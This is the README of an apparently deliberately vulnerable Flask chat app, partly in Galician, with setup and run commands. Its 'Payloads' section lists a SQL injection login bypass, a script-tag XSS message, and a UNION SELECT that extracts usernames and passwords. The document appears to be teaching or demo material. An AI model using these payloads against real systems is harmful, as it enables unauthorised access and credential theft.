# Todomal Chat:

## Install
```shell
python -m venv venv
source ./venv/bin/activate
pip install -r requirements.txt
```

## Run
```shell
source ./venv/bin/activate
flask run -h 0.0.0.0 -p 8080
```

## Payloads
### /login
* Nome: `" OR 1 = 1; --`
### /chat
* Mensaxe: `Mensaxe envelenada <script>alert("Hacked!💀")</script>`
* Menxaxe: `' UNION SELECT username, password FROM users --`